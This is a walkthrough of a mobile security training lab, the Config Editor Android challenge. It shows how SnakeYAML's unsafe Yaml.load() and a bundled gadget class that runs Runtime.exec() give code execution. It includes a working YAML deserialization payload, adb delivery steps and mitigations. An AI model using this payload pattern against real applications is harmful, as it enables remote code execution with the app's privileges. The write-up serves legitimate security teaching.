---
title: "Config Editor - Mobile Hacking Labs (SnakeYAML Deserialization → RCE)"
published: 2026-02-06
description: "A full walkthrough of the Mobile Hacking Labs Config Editor challenge: the app parses user-supplied YAML with SnakeYAML's unsafe Yaml.load(), so a crafted tag instantiates a bundled gadget class whose constructor runs Runtime.exec() - a loaded config file becomes remote code execution (CVE-2022-1471)."
tags: [android, mobile-hacking-lab, mhl, deserialization, snakeyaml, cve-2022-1471, rce, gadget, reverse-engineering]
category: "mobile"
chain: ["App loads a .yml config", "Yaml.load() on untrusted input", "!! tag instantiates LegacyCommandUtil", "constructor runs Runtime.exec()", "RCE with the app's privileges"]
draft: false
---

## The challenge

Config Editor is a Mobile Hacking Labs RCE challenge. The target app is `com.mobilehackinglab.configeditor`, and it lets the user open and edit configuration files written in **YAML**. The task is to turn "loading a config file" into remote code execution. The bug is a textbook one once you see where the YAML is parsed: **unsafe deserialization** with SnakeYAML.

Tools: **jadx-gui** for the static review, and **adb** to deliver the payload.

## Why YAML parsing can be RCE

SnakeYAML is a popular Java YAML library. Its `Yaml.load()` method is **unsafe on untrusted input**: YAML supports type tags (`!!some.java.Class`) that tell the parser to **instantiate that Java class** during loading. If an attacker controls the YAML, they can name any class the app ships and have it constructed - and if that class does something dangerous **in its constructor** (a "gadget"), the dangerous action runs as a side effect of parsing. This is the class of bug behind **CVE-2022-1471**.

## Finding the sink in jadx-gui

Open the APK in **jadx-gui** and trace how a loaded config is parsed. The app passes the file contents straight to SnakeYAML's unsafe entry point:

```java
Yaml yaml = new Yaml();
Object config = yaml.load(fileContents);   // untrusted YAML -> arbitrary object instantiation
```

`load()` (as opposed to `loadAs()` with a safe constructor) will happily honour `!!`-tagged types in the document, so the next question is: does the app ship a class that is dangerous to construct?

## The gadget

It does. Searching the decompiled classes, `com.mobilehackinglab.configeditor.LegacyCommandUtil` executes a shell command **in its constructor**:

```java
// com.mobilehackinglab.configeditor.LegacyCommandUtil
public LegacyCommandUtil(String command) {
    Runtime.getRuntime().exec(command);   // runs during deserialization
}
```

That is the perfect gadget: a class on the app's own classpath whose construction runs an arbitrary command. YAML can construct it and pass our command as the constructor argument.

## The vulnerability

- The app calls **`Yaml.load()` on attacker-controlled YAML**, allowing arbitrary class instantiation from `!!` tags (CVE-2022-1471 pattern).
- The app bundles a **gadget**, `LegacyCommandUtil`, whose constructor calls `Runtime.getRuntime().exec()`.
- Loading a crafted `.yml` therefore runs our command with the app's privileges - no further interaction needed.

## Building the payload

The malicious config names the gadget class with a `!!` tag and passes the command to run as its constructor argument. Here it drops a marker file to prove execution:

```yaml
# rce.yml
!!com.mobilehackinglab.configeditor.LegacyCommandUtil [
  "touch /data/data/com.mobilehackinglab.configeditor/files/rcesuccess.txt",
]
```

When SnakeYAML parses this, it constructs `LegacyCommandUtil("touch …")`, and the constructor executes the command.

## Running it

Push the YAML to the device and open it with the app's **Load** feature (file picker / VIEW intent):

```bash
adb push rce.yml /sdcard/Download/rce.yml
# in the app: Load -> pick /sdcard/Download/rce.yml
```

Then confirm the command ran by checking for the marker file in the app's private storage:

```text
vbox86p:/data/data/com.mobilehackinglab.configeditor/files # ls
rcesuccess.txt
```

The file exists, which means `exec()` ran during deserialization. Swapping the command for a reverse shell, data copy, or anything else gives full RCE with the app's privileges.

## Mitigations

- **Never call `Yaml.load()` on untrusted input.** Use `new Yaml(new SafeConstructor())` (or `loadAs` with an explicit, allow-listed type) so arbitrary classes cannot be instantiated.
- **Upgrade SnakeYAML** to a version where `SafeConstructor` is the default (post CVE-2022-1471), and pin a safe configuration.
- **Do not ship command-executing gadgets.** A class that runs `Runtime.exec()` in its constructor is dangerous regardless of the parser; remove or guard it.
- **Treat every config/import path as untrusted input** and parse it with a strict, type-limited deserializer.
